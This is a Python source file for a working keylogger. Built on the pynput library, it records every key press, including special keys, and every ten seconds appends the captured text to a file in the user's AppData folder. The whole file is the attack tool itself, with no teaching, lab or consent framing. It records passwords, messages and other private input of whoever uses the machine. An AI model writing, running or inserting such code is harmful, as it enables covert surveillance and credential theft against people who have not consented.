#!/usr/bin/env python3
import os
import threading
from pynput.keyboard import Key, Listener

KEYLOGGER_PATH = os.path.join(os.environ.get("appdata", os.getcwd()), "keylogger.txt")
FLUSH_INTERVAL = 10.0


class Keylogger:
    def __init__(self, path=KEYLOGGER_PATH, interval=FLUSH_INTERVAL):
        self.path = path
        self.interval = interval
        self.keys = []
        self.lock = threading.Lock()
        self.stop_event = threading.Event()
        self.timer = None
        self.listener = None

    def process_keys(self, key):
        with self.lock:
            if hasattr(key, "char") and key.char:
                self.keys.append(key.char)
            elif key == Key.space:
                self.keys.append(" ")
            elif key == Key.enter:
                self.keys.append("\n")
            elif key == Key.tab:
                self.keys.append("\t")
            elif key == Key.backspace:
                self.keys.append("[BACKSPACE]")
            else:
                self.keys.append(f"[{key}]")

    def write_keys(self):
        with self.lock:
            if not self.keys:
                return
            os.makedirs(os.path.dirname(self.path), exist_ok=True)
            with open(self.path, "a", encoding="utf-8", errors="ignore") as fin:
                fin.write("".join(self.keys))
            self.keys = []

    def report(self):
        self.write_keys()
        if not self.stop_event.is_set():
            self.timer = threading.Timer(self.interval, self.report)
            self.timer.daemon = True
            self.timer.start()

    def start(self):
        self.listener = Listener(on_press=self.process_keys)
        self.listener.start()
        self.report()
        self.listener.join()

    def stop(self):
        self.stop_event.set()
        if self.timer:
            self.timer.cancel()
        if self.listener:
            self.listener.stop()
        self.write_keys()


keylogger = Keylogger()


def start():
    keylogger.start()


if __name__ == "__main__":
    start()
